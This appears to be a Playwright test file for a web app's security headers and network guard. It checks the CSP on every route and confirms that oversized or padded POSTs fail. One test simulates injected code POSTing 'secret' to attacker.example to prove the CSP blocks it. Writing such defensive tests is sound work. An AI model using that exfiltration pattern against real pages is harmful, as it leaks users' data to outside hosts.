import { test as plain } from '@playwright/test';
import { contentSecurityPolicy } from '../security-headers.ts';
import { PAGES, TOOLS } from '../src/tools.ts';
import { expect, test } from './fixtures.ts';

test('every route is served with the strict CSP and security headers', async ({ request }) => {
  for (const path of [
    ...PAGES.map((p) => p.path),
    ...TOOLS.map((t) => t.path),
    '/does-not-exist',
  ]) {
    const res = await request.get(path);
    const headers = res.headers();
    expect(headers['content-security-policy']).toBe(contentSecurityPolicy());
    expect(headers['x-content-type-options']).toBe('nosniff');
    expect(headers['referrer-policy']).toBe('strict-origin-when-cross-origin');
    expect(headers['x-frame-options']).toBe('DENY');
  }
});

// Without the guard fixture: this test deliberately provokes a violation.
plain('the CSP stops injected code from sending data to another host', async ({ page }) => {
  await page.goto('/');
  const outcome = await page.evaluate(async () => {
    const seen: string[] = [];
    document.addEventListener('securitypolicyviolation', (e) => seen.push(e.violatedDirective));
    try {
      await fetch('https://attacker.example/steal', { method: 'POST', body: 'secret' });
      return { sent: true, seen };
    } catch {
      await new Promise((r) => setTimeout(r, 100));
      return { sent: false, seen };
    }
  });
  expect(outcome.sent).toBe(false);
  expect(outcome.seen).toContain('connect-src');
});

// Self-test of the guard itself: a large same-origin POST must fail the test.
test.fail('the network guard fails a test that sends a file-sized body', async ({ page }) => {
  await page.goto('/');
  await page.evaluate(() =>
    fetch('/', { method: 'POST', body: 'x'.repeat(4096) }).catch(() => undefined),
  );
});

// Self-test: the vote exception is exact. A vote carrying anything extra still fails the test.
test.fail(
  'the network guard fails a vote that carries anything more than the vote',
  async ({ page }) => {
    await page.goto('/merge');
    await page.evaluate(() =>
      fetch('/api/vote', {
        method: 'POST',
        body: JSON.stringify({
          tool: '/merge',
          vote: 'up',
          version: '1.0.0',
          file: 'contract.pdf',
        }),
      }).catch(() => undefined),
    );
  },
);
